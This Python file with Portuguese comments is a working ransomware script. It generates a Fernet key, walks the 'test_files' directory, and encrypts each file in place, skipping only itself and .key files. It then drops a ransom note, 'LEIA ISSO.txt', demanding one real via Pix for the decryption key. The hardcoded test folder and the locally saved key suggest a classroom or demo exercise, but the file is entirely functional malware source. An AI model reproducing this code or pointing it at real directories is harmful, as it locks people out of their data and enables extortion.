from cryptography.fernet import Fernet # - Biblioteca para cripografia e descriptografia
import os

def gerar_chave():
    chave = Fernet.generate_key() # - Gera uma chave de criptografia 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave) # - Salva a chave em um arquivo para descriptografia

def carregar_chave():
    return open("chave.key", "rb").read()


def criptografar_arquivo(arquivo,chave): 
    f = Fernet(chave) 
    with open(arquivo,"rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo,"wb") as file:
        file.write(dados_encriptados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz,nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 real no meu pix e eu envio a chave pra descriptografar")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo,chave)
    criar_mensagem_resgate()
    print("Ransoware executado!")

if __name__ == "__main__": # - Assim que o script for executado diretamente, a função será chamada
    main()

